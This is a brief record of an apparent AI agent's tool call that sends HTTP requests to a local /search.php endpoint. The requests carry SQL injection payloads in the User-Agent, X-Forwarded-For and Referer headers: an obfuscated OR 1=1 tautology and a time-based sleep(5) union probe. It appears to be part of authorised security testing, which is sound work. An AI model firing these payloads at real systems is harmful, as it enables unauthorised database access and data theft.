# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-requests":3,"packet":"POST /search.php HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nUser-Agent: {{params(p)}}\r\nX-Forwarded-For: {{params(p)}}\r\nReferer: {{params(p)}}\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nusername=x","variables":{"p":["normal-test","x'/**/OR/**/1=1#","x'/**/union/**/select/**/sleep(5)#"]}},"identifier":"search_header_sqli2"}
```

